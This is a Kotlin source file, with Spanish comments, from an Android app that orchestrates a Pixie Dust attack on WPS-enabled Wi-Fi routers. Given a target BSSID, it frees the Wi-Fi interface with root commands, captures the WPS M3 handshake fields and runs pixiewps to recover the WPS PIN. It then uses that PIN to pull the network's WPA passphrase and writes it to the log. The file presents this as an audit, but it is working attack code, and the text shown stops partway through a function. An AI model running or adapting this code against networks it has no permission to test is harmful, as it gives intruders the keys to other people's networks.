/*
 * AmWF - Android WiFi Monitor Mode Controller
 * Copyright (C) 2026 Hitomatito
 *
 * SPDX-License-Identifier: GPL-3.0-or-later
 */

package com.hitomatito.amwf.wifi.pixiedust

import android.content.Context
import android.net.wifi.WifiManager
import android.util.Log
import com.hitomatito.amwf.R
import com.hitomatito.amwf.ShellExecutor
import java.util.Collections
import kotlinx.coroutines.CancellationException
import kotlinx.coroutines.CoroutineDispatcher
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.coroutineScope
import kotlinx.coroutines.delay
import kotlinx.coroutines.ensureActive
import kotlinx.coroutines.isActive
import kotlinx.coroutines.withContext

/**
 * Orquestador del ataque Pixie Dust nativo.
 *
 * Flujo (implementación original de AmWF, GPL-3.0-or-later):
 *   1. Prepara binarios nativos (wpa_supplicant, wpa_cli, pixiewps, libnl) desde assets.
 *   2. Opcionalmente desactiva el WiFi del sistema (svc wifi disable) para liberar la interfaz.
 *   3. Lanza su propio wpa_supplicant con -K -d para volcar las claves WPS
 *      completas por stdout (binario sin CONFIG_ANDROID_LOG; el de Android
 *      las truncaría a 32 bytes en logcat).
 *   4. Espera el socket de control y verifica respuesta PONG vía wpa_cli.
 *   5. Envía wps_reg con un PIN conocido para provocar el intercambio M3.
 *   6. Parsea los 6 campos M3 (E-Nonce, PKE, PKR, AuthKey, E-Hash1, E-Hash2).
 *   7. Ejecuta pixiewps con esos argumentos y recupera el PIN WPS.
 *   8. Opcionalmente obtiene el PSK WPA mediante provisión WPS con el PIN hallado.
 *   9. Limpia procesos y restaura el estado del WiFi en [finally].
 *
 * El trabajo pesado vive en colaboradores: [SupplicantProcesses] (arranque,
 * comandos y parada del supplicant), [PixiewpsExecutor] (ejecución del
 * binario), [PixiePskExtractor] (provisión WPS con el PIN) y
 * [PixieAuditLog] (persistencia del log). Aquí solo queda la secuencia de
 * fases, los reintentos de captura M3 y la limpieza/restauración del WiFi.
 *
 * Las dependencias llegan inyectadas por constructor (ver § gateways en
 * PixieDustGateways.kt) para que los tests JVM puedan sustituirlas por fakes.
 * En producción se construyen con [PixieDustRunner.create].
 *
 * @param ioDispatcher Dispatcher para operaciones de E/S (inyectado para testabilidad).
 */
internal class PixieDustRunner(
    private val ioDispatcher: CoroutineDispatcher = Dispatchers.IO,
    private val onLog: (String) -> Unit = {},
    private val onStage: (PixieDustStage) -> Unit = {},
    private val supplicant: SupplicantGateway,
    private val pixiewps: PixiewpsGateway,
    private val pskExtractor: PskExtractorGateway,
    private val nativeBinaries: NativeBinariesGateway,
    private val auditLog: AuditLogGateway,
    private val attackRestore: AttackRestoreGateway,
    private val strings: (Int, Array<out Any>) -> String,
    private val shellExec: (String, Int) -> ShellExecutor.Result,
    private val isWifiEnabled: () -> Boolean?
) {

    // Validación estricta de BSSID (evita inyección de comandos en shell).
    private val BSSID_REGEX = Regex("^[0-9A-Fa-f]{2}(:[0-9A-Fa-f]{2}){5}$")
    // Nombre de interfaz alfanumérico simple (evita inyección).
    private val IFACE_REGEX = Regex("^[a-zA-Z0-9]+$")

    // Intentos silenciosos (AP mudo, sin asociación ni M1) seguidos que
    // cortan la auditoría: señal débil/fuera de alcance, o un AP visible que
    // ignora el registro WPS (bloqueo o sesión atascada).
    private val MAX_SILENT_ATTEMPTS = 2

    // Límites de tiempo y reintentos: una sola fuente de verdad en
    // PixieTiming (el watchdog del supplicant se deriva de estos valores).
    private val MAX_ATTACK_ROUNDS = 3
    private val M3_CAPTURE_TIMEOUT_MS = PixieTiming.M3_CAPTURE_TIMEOUT_MS
    // `svc wifi enable` puede devolver 0 antes de que el framework encienda el
    // radio; se comprueba el estado real y se reintenta.
    private val WIFI_RESTORE_ATTEMPTS = 3
    private val WIFI_RESTORE_RETRY_MS = 1_000L
    // Segunda lectura tras la confirmacion inicial: en MIUI el estado puede
    // revocarse justo despues de reportar "enabled".
    private val WIFI_RESTORE_SETTLE_MS = 1_500L


    /**
     * Mensajes de alto nivel del ataque (decisiones, PIN hallado, PSK, etc.).
     * Las líneas crudas del supplicant/pixiewps se guardan aparte en
     * `rawOutput` para no duplicarlas en el log de auditoría.
     *
     * `log()` puede invocarse desde el hilo lector del supplicant, así que la
     * lista debe ser segura para acceso concurrente.
     */
    private val auditEvents = Collections.synchronizedList(mutableListOf<String>())

    /**
     * true si esta ejecución intentó desactivar un WiFi que estaba encendido.
     * Se usa en [cleanup] para no encender el WiFi del usuario si ya estaba
     * apagado antes de empezar.
     */
    @Volatile
    private var wifiDisabledByAttack = false

    /**
     * true cuando [cleanup] ya terminó su intento de restauración. [cancel] y el
     * `finally` de [runAttack] pueden llamarlo: la segunda llamada no debe
     * repetir `svc wifi enable` ni volver a registrar "Cleanup done".
     */
    @Volatile
    private var cleanupDone = false

    /**
     * Hitos de tiempo del ataque en curso (nanosegundos de `System.nanoTime`),
     * para la sección «Resumen» del log. `synchronizedList` porque [cleanup]
     * puede marcarlos desde el hilo de cancelación mientras el `finally`
     * persiste.
     */
    private val auditTimings =
        Collections.synchronizedList(mutableListOf<PixieAuditLog.AuditTiming>())

    /** Rondas consumidas por el ataque en curso (para el resumen del log). */
    @Volatile
    private var attackRoundsUsed = 0

    /** Modo de pixiewps detectado en la última ronda analizada. */
    @Volatile
    private var attackPixiewpsMode: Int? = null

    /** true si el ataque consumió su ronda de rescate full-band. */
    @Volatile
    private var attackFullBandFallback = false

    /**
     * Ejecuta una auditoría Pixie Dust contra el BSSID dado.
     *
     * @param bssid Dirección MAC del objetivo (validada estrictamente).
     * @param interfaceName Nombre de la interfaz WiFi (por defecto "wlan0").
     * @param ssid SSID de la red (opcional, necesario para extraer el PSK).
     * @param freqMHz Frecuencia del objetivo en MHz (opcional): limita el
     * escaneo del supplicant a su canal y afina el motivo de fallo si el AP
     * no responde.
     * @param levelDbm Señal (RSSI) del objetivo al seleccionarlo (opcional):
     * queda registrada en la cabecera del log para correlacionar resultados
     * con la calidad del enlace.
     * @return [PixieDustResult] con el resultado de la auditoría.
     */
    suspend fun runAttack(
        bssid: String,
        interfaceName: String = "wlan0",
        ssid: String? = null,
        freqMHz: Int? = null,
        levelDbm: Int? = null
    ): PixieDustResult = withContext(ioDispatcher) {
        ensureActive()
        auditEvents.clear()
        auditTimings.clear()
        cleanupDone = false
        attackRoundsUsed = 0
        attackPixiewpsMode = null
        attackFullBandFallback = false
        stage(PixieDustStage.PREPARING)
        markTiming(AuditTimingLabels.START)

        log("[*] ===== PIXIE DUST ATTACK START =====")
        log("[*] BSSID: $bssid | Interface: $interfaceName | SSID: $ssid | freq: ${freqMHz ?: "unknown"}")
        log("[*] Arch suffix: ${nativeBinaries.archSuffix().ifEmpty { "(none)" }}")

        val target = PixieAuditLog.Target(bssid, ssid, freqMHz, interfaceName, levelDbm)
        val rawOutput = StringBuilder()
        // Resultado final para el log de auditoría: `finally` no puede leer
        // las variables locales de cada `return`, así que se conserva aquí.
        var auditResult: PixieDustResult? = null

        // --- Validaciones de entrada (seguridad: evita inyección de comandos) ---
        if (!BSSID_REGEX.matches(bssid)) {
            val failure = PixieDustResult.Failure(
                bssid = bssid,
                reason = strings(R.string.pixie_reason_invalid_bssid, arrayOf(bssid)),
                rawOutput = ""
            )
            // Salida antes del try principal: se persiste aquí porque el
            // finally no se ejecutará.
            persistAuditLog(failure, target, rawOutput)
            return@withContext failure
        }
        if (!IFACE_REGEX.matches(interfaceName)) {
            val failure = PixieDustResult.Failure(
                bssid = bssid,
                reason = strings(R.string.pixie_reason_invalid_interface, arrayOf(interfaceName)),
                rawOutput = ""
            )
            persistAuditLog(failure, target, rawOutput)
            return@withContext failure
        }

        // --- Preparar binarios nativos (best-effort: copia los assets a filesDir) ---
        // Debe ejecutarse ANTES de comprobar faltantes: en el primer arranque
        // los binarios empaquetados aún no están copiados.
        // Si esto lanza, no habrá `finally` que persista el log: se captura
        // aquí y se registra igual.
        log("[*] Preparing native binaries...")
        val missing = try {
            nativeBinaries.prepare()
        } catch (e: Exception) {
            ShellExecutor.logE(TAG, "Error preparando binarios nativos", e)
            val failure = PixieDustResult.Failure(
                bssid = bssid,
                reason = strings(
                    R.string.pixie_error_detail,
                    arrayOf(e.message ?: e.javaClass.simpleName)
                ),
                rawOutput = ""
            )
            persistAuditLog(failure, target, rawOutput)
            return@withContext failure
        }
        if (missing.isNotEmpty()) {
            log("[-] Missing native assets: ${missing.joinToString(", ")}")
            val failure = PixieDustResult.Failure(
                bssid = bssid,
                reason = nativeBinaries.missingBinariesMessage(missing).orEmpty(),
                rawOutput = ""
            )
            persistAuditLog(failure, target, rawOutput)
            return@withContext failure
        }
        log("[+] Native binaries ready")
        markTiming(AuditTimingLabels.BINARIES_READY)

        var currentSupplicant: SupplicantProcesses.Handle? = null

        // Rechazos de asociación acumulados a nivel de ataque (todas las
        // rondas e intentos). Un AP que filtra la asociación nunca deja que
        // un parse() individual llegue al umbral; el presupuesto global
        // aborta antes de agotar rondas en `scan timeout` y timeouts.
        val assocRejectTracker = M3Parser.AssocRejectTracker()

        // Justo antes del try: el par started/finished queda emparejado por
        // construcción (el finally siempre persiste, y la persistencia es la
        // que libera el flag), así ninguna excepción puede dejarlo pegado.
        // Mientras esté tomado, ningún onCreate aplica la restauración
        // pendiente: tras un recreate (config change) encendería el radio en
        // mitad de la captura y borraría el marcador del ataque vivo. Las
        // salidas tempranas de arriba no tocan el radio y no lo marcan; su
        // persist re-libera un flag que nunca tomaron, lo cual es inocuo.
        attackRestore.markAttackStarted()
        try {
            stage(PixieDustStage.DISABLING_WIFI)

            // --- Desactivar el WiFi del sistema ---
            // wlan0 la comparten el framework y el wpa_supplicant empaquetado;
            // sin liberar la interfaz el intercambio M1–M3 no llega a completarse.
            // Solo se restaura al terminar si estaba encendido antes: nunca se
            // enciende el WiFi del usuario si lo tenía apagado.
            val wifiWasEnabled = isWifiEnabled() == true
            if (wifiWasEnabled) {
                log("[*] Disabling system WiFi (svc wifi disable)...")
                // Antes del disable, no después: si el proceso muere en esa
                // ventana, el marcador ya está en disco y el siguiente arranque
                // enciende el radio (mismo patrón que radio_touched del check).
                val wifiOff = synchronized(this@PixieDustRunner) {
                    if (cleanupDone) throw CancellationException()
                    attackRestore.markWifiDisabled()
                    // El comando puede apagar el radio y luego fallar o expirar.
                    wifiDisabledByAttack = true
                    execSu("svc wifi disable", timeoutSeconds = 5)
                }
                log("[*] svc wifi disable -> exit=${wifiOff.exitCode}")
                if (wifiOff.exitCode == 0) {
                    // Si cancelan durante esta espera, el finally exterior
                    // restaura el WiFi y guarda el log de auditoría.
                    delay(2000)
                } else {
                    log("[!] Warning: svc wifi disable returned non-zero; will restore WiFi state anyway")
                }
            } else {
                log("[*] System WiFi already off; skipping svc wifi disable")
            }

            var m3Data: M3Parser.M3Data? = null
            var m5m7: M3Parser.M5M7Capture? = null
            var captureReason: String? = null
            var captureConfigError: Int? = null
            var wpsPin: String? = null
            var pixieFailureReason: String? = null
            // Ronda de rescate full-band: se consume una sola vez si el escaneo
            // restringido al canal del objetivo nunca llegó a ver al AP. Se
            // lleva en un campo (no en una local) para que llegue al resumen.
            attackFullBandFallback = false

            // Cada ronda captura claves DH frescas. El diagnóstico de pixiewps
            // de una ronda ajusta la siguiente (modo, tiempo y ventana M5/M7).
            for (round in 1..MAX_ATTACK_ROUNDS) {
                ensureActive()
                if (assocRejectTracker.exhausted()) {
                    log("[-] El AP rechazó la asociación repetidamente; no se inicia una nueva ronda")
                    captureReason = captureReason
                        ?: strings(R.string.pixie_reason_assoc_rejected, emptyArray())
                    break
                }
                // La ronda solo cuenta cuando de verdad va a correr: el break
                // de arriba aborta antes de tocar el radio, y el «Rondas» del
                // resumen debe reflejar las rondas que se lanzaron.
                attackRoundsUsed = round
                if (round > 1) {
                    log("[*] Ronda $round/$MAX_ATTACK_ROUNDS con datos frescos")
                    delay((1_000L * round).coerceAtMost(3_000L))
                }

                supplicant.stopAndFlush(currentSupplicant, rawOutput, ::log)
                currentSupplicant = null
                stage(PixieDustStage.STARTING_SUPPLICANT)
                // Tras el fallback full-band ya no se restringe: el objetivo no
                // estaba en el canal que dijo el escaneo de la UI.
                val roundFreqMHz = if (attackFullBandFallback) null else freqMHz
                val handle = supplicant.launch(
                    iface = interfaceName,
                    freqMHz = roundFreqMHz,
                    rawOutput = rawOutput,
                    log = ::log
                ) ?: run {
                    captureReason = strings(R.string.pixie_reason_supplicant_socket, emptyArray())
                    break
                }
                currentSupplicant = handle

                val attempt = captureM3(
                    handle = handle,
                    bssid = bssid,
                    interfaceName = interfaceName,
                    round = round,
                    log = ::log,
                    rawOutput = rawOutput,
                    assocRejectTracker = assocRejectTracker,
                    fullBandFallbackAvailable = freqMHz != null && !attackFullBandFallback
                )
                m3Data = attempt.data
                m5m7 = attempt.m5m7
                captureReason = attempt.failureReason
                captureConfigError = attempt.configError
                if (attempt.fullBandFallback) {
                    // La siguiente ronda escanea full-band: el objetivo no
                    // estaba en el canal que reportó el escaneo de la UI.
                    attackFullBandFallback = true
                }

                if (m3Data == null) {
                    if (attempt.terminal) {
                        // El AP abortó la negociación (p. ej. WPS Setup Locked):
                        // reiniciar el supplicant no cambia el estado del AP.
                        supplicant.stopAndFlush(handle, rawOutput, ::log)
                        currentSupplicant = null
                        break
                    }
                    continue
                }

                log("[+] M3 captured (round $round/$MAX_ATTACK_ROUNDS)")
                markTiming(AuditTimingLabels.M3_CAPTURED)
                // Cierra la sesión WPS en el AP antes de matar el supplicant:
                // si solo se mata, el AP mantiene la sesión abierta y la
                // extracción de PSK choca con ella.
                supplicant.cancelWps(interfaceName, ::log)
                supplicant.stopAndFlush(handle, rawOutput, ::log)
                currentSupplicant = null

                log("[+] M3 captured:")
                log("    E-Nonce: ${m3Data.enrolleeNonce}")
                log("    PKE (peer key): ${m3Data.peerPublicKey}")
                log("    PKR (own key): ${m3Data.ownPublicKey}")
                log("    AuthKey: ${m3Data.authKey}")
                log("    E-Hash1: ${m3Data.eHash1}")
                log("    E-Hash2: ${m3Data.eHash2}")
                if (m5m7 != null && m5m7.hasBoth()) {
                    log("[*] M5/M7 capturados: M5=${m5m7.m5Enc?.length ?: 0} hex, " +
                        "M7=${m5m7.m7Enc?.length ?: 0} hex")
                }

                stage(PixieDustStage.ANALYZING)
                log("[*] Running pixiewps ...")
                val invocation = pixiewps.buildCommand(bssid, m3Data, m5m7)
                log("[*] Pixiewps mode: ${invocation.plan.reason}")
                log("[*] Pixiewps command: ${invocation.command}")
                val outputStart = rawOutput.length
                markTiming(AuditTimingLabels.PIXIEWPS_START)
                val pin = pixiewps.run(invocation, rawOutput, ::log)
                val diagnosis = PixieDiagnosisParser.parse(rawOutput.substring(outputStart))
                log("[*] Diagnóstico pixiewps: ${diagnosis.kind.name} -> ${diagnosis.action.name}")
                diagnosis.mode?.let {
                    attackPixiewpsMode = it
                    log("[*] Modo detectado por pixiewps: $it")
                }
                markTiming(AuditTimingLabels.PIXIEWPS_DONE)

                if (pin != null) {
                    wpsPin = pin
                    log("[+] WPS PIN found: $pin")
                    break
                }
                log("[-] WPS pin not found")

                val canRetry = diagnosis.action == PixieNextAction.RETRY_WITH_NEW_DATA
                if (canRetry && round < MAX_ATTACK_ROUNDS) {
                    log("[*] Reintentando con datos frescos según el diagnóstico")
                    // Candidato al motivo final: si la recaptura de las rondas
                    // siguientes falla, el usuario debe saber qué vio pixiewps
                    // sobre el M3 ya analizado, no solo que la última ventana
                    // quedó vacía.
                    pixieFailureReason =
                        strings(R.string.pixie_reason_retry_new_data, emptyArray())
                    continue
                }
                pixieFailureReason = when {
                    diagnosis.action == PixieNextAction.RETRY_WITH_NEW_DATA ->
                        strings(R.string.pixie_reason_retry_new_data, emptyArray())
                    diagnosis.kind == PixieDiagnosisKind.PROCESS_ERROR ||
                        diagnosis.kind == PixieDiagnosisKind.UNSUPPORTED_SETUP ->
                        strings(R.string.pixie_reason_pixiewps_error, emptyArray())
                    else -> strings(R.string.pixie_not_vulnerable, emptyArray())
                }
                break
            }

            if (wpsPin == null) {
                // Un diagnóstico real sobre un M3 capturado explica el fallo
                // mejor que la recaptura fallida posterior: hay análisis, se
                // cuenta su motivo; si no lo hay, el de captura.
                val reason = if (pixieFailureReason != null) {
                    pixieFailureReason
                } else if (m3Data == null) {
                    captureReason ?: strings(R.string.pixie_reason_no_m3_data, emptyArray())
                } else {
                    strings(R.string.pixie_not_vulnerable, emptyArray())
                }
                log("[-] $reason")
                val failure = PixieDustResult.Failure(
                    bssid = bssid,
                    reason = reason,
                    rawOutput = rawOutput.toString(),
                    // Solo con el M3 vacío el código corresponde al motivo del
                    // fallo; con M3 analizado, el veredicto es de pixiewps y
                    // no hay `config_error` que reportar.
                    wpsConfigError = if (m3Data == null) captureConfigError else null
                )
                auditResult = failure
                return@withContext failure
            }

            var wpaPsk: String? = null
            val targetSsid = ssid?.takeIf { it.isNotBlank() }
            if (targetSsid != null) {
                stage(PixieDustStage.EXTRACTING_PSK)
                log("[*] Obtaining WPA PSK via WPS provisioning...")
                markTiming(AuditTimingLabels.PSK_START)
                wpaPsk = pskExtractor.extract(
                    bssid = bssid,
                    iface = interfaceName,
                    freqMHz = freqMHz,
                    ssid = targetSsid,
                    pin = wpsPin,
                    rawOutput = rawOutput,
                    log = ::log
                )
                if (wpaPsk != null) {
                    log("[+] WPA PSK obtained: $wpaPsk")
                } else {
                    log("[-] WPA PSK not obtained")
                }
                markTiming(AuditTimingLabels.PSK_DONE)
            } else {
                log("[*] Skipping PSK extraction (SSID unknown or empty)")
            }

            val success = PixieDustResult.Success(
                bssid = bssid,
                ssid = ssid,
                wpsPin = wpsPin,
                wpaPsk = wpaPsk,
                rawOutput = rawOutput.toString()
            )
            auditResult = success
            return@withContext success

        } finally {
            try {
                // La cola puede conservar las últimas líneas del supplicant:
                // se vuelcan antes de que cleanup borre el directorio de
                // control y mate los procesos.
                supplicant.stopAndFlush(currentSupplicant, rawOutput, ::log)
            } finally {
                try {
                    cleanup()
                } finally {
                    // Salida sin resultado (normalmente cancelación del
                    // usuario): queda constancia explícita en el log de
                    // auditoría en vez de un "SIN RESULTADO" sin contexto.
                    if (auditResult == null) {
                        log("[!] Ataque interrumpido o cancelado antes de obtener un resultado")
                    }
                    // Incluso si la restauración falla, ningún camino debe
                    // perder el registro. Se ejecuta tras cleanup() para
                    // incluir también sus mensajes cuando sea posible.
                    persistAuditLog(auditResult, target, rawOutput)
                }
            }
        }
    }

    /**
     * Cancela cualquier proceso en curso y restaura el estado del WiFi.
     * Es bloqueante (ejecuta `su`), así que debe llamarse fuera del hilo
     * principal. Es idempotente.
     */
    fun cancel() {
        cleanup()
    }

    // ========================================================================
    // Pasos internos del ataque
    // ========================================================================

    private suspend fun captureM3(
        handle: SupplicantProcesses.Handle,
        bssid: String,
        interfaceName: String,
        round: Int,
        log: (String) -> Unit,
        rawOutput: StringBuilder,
        assocRejectTracker: M3Parser.AssocRejectTracker,
        fullBandFallbackAvailable: Boolean
    ): M3Attempt = coroutineScope {
        val maxAttempts = PixieTiming.ATTEMPTS_PER_ROUND
        // El motivo final se muestra solo cuando fallan todas las rondas: el
        // total real de intentos es rondas completadas × intentos por ronda.
        val attemptsSoFar = round * maxAttempts
        var lastIncomplete: M3Parser.M3Capture.Incomplete? = null
        var anyRegAccepted = false
        // Intentos silenciados seguidos (ninguna línea de progreso tras
        // wps_reg): el AP está mudo (señal débil, fuera de alcance). Dos
        // silencios consecutivos cortan la auditoría con el motivo real en
        // vez de agotar los 9 intentos en timeouts de escaneo.
        var consecutiveSilentAttempts = 0

        for (attempt in 1..maxAttempts) {
            ensureActive()
            if (assocRejectTracker.exhausted()) {
                log("[-] El AP agotó el presupuesto de rechazos de asociación; abortando la auditoría")
                return@coroutineScope M3Attempt(
                    data = null,
                    failureReason = strings(R.string.pixie_reason_assoc_rejected, emptyArray()),
                    m5m7 = null,
                    terminal = true
                )
            }
            if (attempt > 1) {
                log("[-] M3 incomplete, retrying wps_reg (attempt $attempt/$maxAttempts)...")
                // Backoff progresivo: reintentar inmediatamente solo sirve para
                // acumular rechazos y timeouts de escaneo.
                delay((750L * attempt).coerceAtMost(PixieTiming.MAX_ATTEMPT_BACKOFF_MS))
            }

            // Descartar líneas de la ronda anterior (p. ej. un WPS-FAIL que
            // llegó tarde). Si no se hace, el parser puede consumir ese FAIL
            // antes del M3 de la ronda actual y abortar los reintentos.
            supplicant.discardStale(handle.lines)

            stage(PixieDustStage.REGISTERING_WPS)
            log("[*] Sending wps_reg with PIN $WPS_REG_PIN_DEFAULT...")
            val regResult = supplicant.sendWpsReg(bssid, interfaceName, log)
            rawOutput.append(regResult.output).append("\n")

            if (!isWpsRegAccepted(regResult)) {
                log("[-] wps_reg not accepted (exit=${regResult.exitCode}), retrying...")
                // Backoff progresivo también aquí: la interfaz puede no estar
                // lista todavía y martillearla no acelera nada.
                delay((750L * attempt).coerceAtMost(2_000L))
                continue
            }
            anyRegAccepted = true

            stage(PixieDustStage.CAPTURING_M3)
            log("[*] Capturing M3 fields...")
            // M3Parser gestiona su propio timeout; envolverlo en withTimeout
            // podía descartar un M3 completo que llegara justo en el límite.
            val capture = M3Parser.parse(
                lines = handle.lines,
                timeoutMs = M3_CAPTURE_TIMEOUT_MS,
                cancelRequested = { !isActive },
                assocRejectTracker = assocRejectTracker,
                onLine = { line -> supplicant.recordLine(line, rawOutput, log) },
                onM5M7 = { d ->
                    log("[*] WPS-M5/M7 captured: M5=${d.m5Enc?.length ?: 0} hex, M7=${d.m7Enc?.length ?: 0} hex")
                }
            )

            when (capture) {
                is M3Parser.M3Capture.Complete ->
                    return@coroutineScope M3Attempt(capture.data, null, capture.m5m7)
                is M3Parser.M3Capture.Incomplete -> {
                    consecutiveSilentAttempts = 0
                    lastIncomplete = capture
                    if (capture.missing.isEmpty()) {
                        // Visto en campo: el usuario cancela dentro del dwell de
                        // 4 s con los 6 campos ya capturados; la cancelación
                        // devuelve Incomplete(6, []) y hay que dejar constancia
                        // honesta: no es un fallo de captura.
                        log("[-] M3 capture interrupted: 6/6 fields captured, but the attack was cancelled before pixiewps")
                    } else {
                        log("[-] M3 capture incomplete: ${capture.capturedCount}/6, missing: ${capture.missing.joinToString()}")
                    }
                }
                is M3Parser.M3Capture.NoResponse -> {
                    consecutiveSilentAttempts++
                    log("[-] El AP no responde a wps_reg (ni asociación ni M1)")
                    if (consecutiveSilentAttempts >= MAX_SILENT_ATTEMPTS) {
                        // Distingue un AP fuera de alcance de uno visible que
                        // ignoró el registro WPS (visto en campo a -77 dBm: no
                        // era la señal). El BSSID solo cuenta si apareció en un
                        // escaneo o selección de BSS del supplicant, no en el
                        // eco del propio comando wps_reg, que se imprime
                        // siempre.
                        val bssidSeen = M3Parser.bssidVisibleInSupplicantOutput(
                            rawOutput.toString(), bssid
                        )
                        if (shouldFallbackToFullBandScan(bssidSeen, fullBandFallbackAvailable)) {
                            // El escaneo restringido al canal del objetivo nunca
                            // lo vio: puede haber cambiado de canal tras el
                            // escaneo de la UI (auto-channel del router). Se pide
                            // a runAttack una ronda full-band que lo encuentre
                            // en el canal nuevo antes de dar por muerta la
                            // auditoría.
                            log("[*] El objetivo no apareció en el canal escaneado; reintentando con escaneo full-band (¿cambió de canal el router?)")
                            // No terminal y sin motivo: runAttack consume el
                            // reintento y relanza el supplicant ya sin freq_list.
                            return@coroutineScope M3Attempt(
                                data = null,
                                failureReason = null,
                                m5m7 = null,
                                fullBandFallback = true
                            )
                        }
                        if (bssidSeen) {
                            log("[-] El AP aparece en los escaneos pero no respondió al registro WPS (posible bloqueo WPS o sesión atascada)")
                        }
                        val reasonRes = if (bssidSeen) {
                            R.string.pixie_reason_no_response_visible
                        } else {
                            R.string.pixie_reason_no_response
                        }
                        return@coroutineScope M3Attempt(
                            data = null,
                            failureReason = strings(reasonRes, emptyArray()),
                            m5m7 = null,
                            terminal = true
                        )
                    }
                }
                is M3Parser.M3Capture.Failed -> {
                    // El AP abortó la sesión (p. ej. WPS bloqueado). Reintentar
                    // de inmediato no sirve: el bloqueo no se libera en segundos.
                    // El motivo se registra una sola vez en runAttack.
                    return@coroutineScope M3Attempt(
                        data = null,
                        failureReason = wpsFailureReason(capture.configError),
                        m5m7 = null,
                        terminal = true,
                        configError = capture.configError
                    )
                }
                is M3Parser.M3Capture.Aborted ->
                    // Condición que no cambia al reintentar (PBC-only, AP que
                    // rechaza la asociación): se aborta con el motivo real.
                    return@coroutineScope M3Attempt(
                        data = null,
                        failureReason = strings(capture.reasonRes, emptyArray()),
                        m5m7 = null,
                        terminal = true
                    )
            }
        }

        val reason = when {
            !anyRegAccepted -> strings(R.string.pixie_reason_wps_reg_rejected, emptyArray())
            lastIncomplete != null -> strings(
                R.string.pixie_reason_capture_incomplete,
                arrayOf(
                    attemptsSoFar,
                    lastIncomplete.capturedCount,
                    lastIncomplete.missing.joinToString(", ")
                )
            )
            else -> strings(R.string.pixie_reason_capture_failed, emptyArray())
        }
        return@coroutineScope M3Attempt(null, reason, null)
    }

    /** Resuelve el mensaje localizado de un error de configuración WPS. */
    private fun wpsFailureReason(configError: Int?): String {
        val reasonRes = M3Parser.configErrorReasonRes(configError)
        return if (configError == null) {
            strings(reasonRes, emptyArray())
        } else {
            strings(reasonRes, arrayOf(configError))
        }
    }

    // ========================================================================
    // Utilidades de shell y limpieza
    // ========================================================================

    private fun execSu(command: String, timeoutSeconds: Int): ShellExecutor.Result =
        shellExec(command, timeoutSeconds)

    /**
     * La limpieza puede invocarse a la vez desde [runAttack] (finally) y desde
     * [cancel] (hilo de la UI). Se serializa para que `svc wifi enable` no se
     * ejecute dos veces y para que dos `pkill`/`rm -rf` no se pisen.
     */
    @Synchronized
    private fun cleanup() {
        if (cleanupDone) return
        markTiming(AuditTimingLabels.CLEANUP_START)
        stage(PixieDustStage.RESTORING)
        val processCleanupOk = cleanupStep("procesos de AmWF") {
            val dir = nativeBinaries.binaryDir()
            // Solo los binarios que lanzamos nosotros (cmdline empieza por su
            // ruta); nunca el supplicant del sistema ni el wrapper `su`.
            val result = execSu(
                "pkill -9 -f '^$dir/(wpa_supplicant|wpa_cli|pixiewps)'",
                timeoutSeconds = 3
            )
            // pkill devuelve 1 también cuando ya no quedan procesos propios.
            when {
                result.exitCode == 0 -> null
                result.exitCode == 1 && result.error.isBlank() -> null
                else -> "exit=${result.exitCode}"
            }
        }
        val directoryCleanupOk = cleanupStep("directorio de control") {
            val result = execSu("rm -rf ${nativeBinaries.ctrlDir()}", timeoutSeconds = 3)
            if (result.exitCode == 0) null else "exit=${result.exitCode}"
        }
        val wifiRestoreOk = if (wifiDisabledByAttack) {
            wifiDisabledByAttack = false
            val restored = cleanupStep("restauración del WiFi") {
                val confirmed = restoreWifi() == true
                attackRestore.clearWifiDisabledMarker(confirmed)
                if (confirmed) null else "estado sin confirmar"
            }
            if (restored) {
                log("[*] Cleanup: restauración del WiFi confirmada")
            } else {
                log("[!] Cleanup: restauración del WiFi pendiente")
            }
            restored
        } else {
            log("[*] Cleanup: no se requirió restaurar el WiFi")
            true
        }
        val completed = processCleanupOk && directoryCleanupOk && wifiRestoreOk
        log(if (completed) "[*] Cleanup done" else "[!] Cleanup: finalizó con incidencias")
        cleanupDone = true
        markTiming(AuditTimingLabels.CLEANUP_DONE)
    }

    private inline fun cleanupStep(operation: String, failureReason: () -> String?): Boolean {
        val failure = try {
            failureReason() ?: return true
        } catch (e: InterruptedException) {
            Thread.currentThread().interrupt()
            "interrumpido"
        } catch (e: Exception) {
            e.javaClass.simpleName
        }
        // No imprimir stderr, comandos ni mensajes de excepciones.
        log("[!] Cleanup: $operation ($failure)")
        return false
    }

    /**
     * Restaura el WiFi comprobando el estado real del framework. `svc wifi
     * enable` puede devolver 0 sin que el radio llegue a encenderse (visto al
     * cancelar) e incluso reportar "enabled" un instante antes de revocar el
     * toggle en MIUI (campo: el cleanup salia con exit=0 y wifi_on=0, dejando
     * el escaneo Pixie sin resultados), así que la confirmacion exige dos
     * lecturas consecutivas —una tras dejar asentar la radio— y se reintenta.
     * Bloquea a propósito: [cleanup] ya se ejecuta fuera del hilo principal.
     */
    private fun restoreWifi(): Boolean? {
        var lastKnown: Boolean? = null
        repeat(WIFI_RESTORE_ATTEMPTS) { index ->
            val r = execSu("svc wifi enable 2>/dev/null", timeoutSeconds = 5)
            log(
                "[*] Cleanup: svc wifi enable -> exit=${r.exitCode} " +
                    "(intento ${index + 1}/$WIFI_RESTORE_ATTEMPTS)"
            )
            lastKnown = wifiEnabled()
            if (lastKnown == true) {
                Thread.sleep(WIFI_RESTORE_SETTLE_MS)
                val settled = wifiEnabled()
                if (settled == true) return true
                lastKnown = settled
                log("[!] Cleanup: el WiFi se reporto encendido pero volvio atras; reintentando")
            }
            if (index < WIFI_RESTORE_ATTEMPTS - 1) Thread.sleep(WIFI_RESTORE_RETRY_MS)
        }
        if (lastKnown == false) {
            log("[!] Cleanup: el WiFi sigue desactivado tras $WIFI_RESTORE_ATTEMPTS intentos")
        } else if (lastKnown == null) {
            log("[!] Cleanup: no se pudo confirmar el estado del WiFi")
        }
        return lastKnown
    }

    /**
     * Estado real del framework para confirmar la restauracion: `dumpsys` y el
     * toggle global deben coincidir; una sola fuente enganaba al cleanup en
     * MIUI. El patron de grep es identico al de
     * [com.hitomatito.amwf.readWifiEnabledState] (`-i` incluido: los ROMs que
     * imprimen "Wifi is" nunca confirmaban sin el).
     */
    private fun wifiEnabled(): Boolean? {
        val framework = execSu(
            "dumpsys wifi 2>/dev/null | grep -m1 -i -E 'Wi-?Fi is'",
            timeoutSeconds = 5
        )
        val setting = execSu("settings get global wifi_on", timeoutSeconds = 3)
        return WifiRestore.combinedEnabled(
            framework = framework.takeIf { it.exitCode == 0 }
                ?.let { WifiRestore.isEnabled(it.output) },
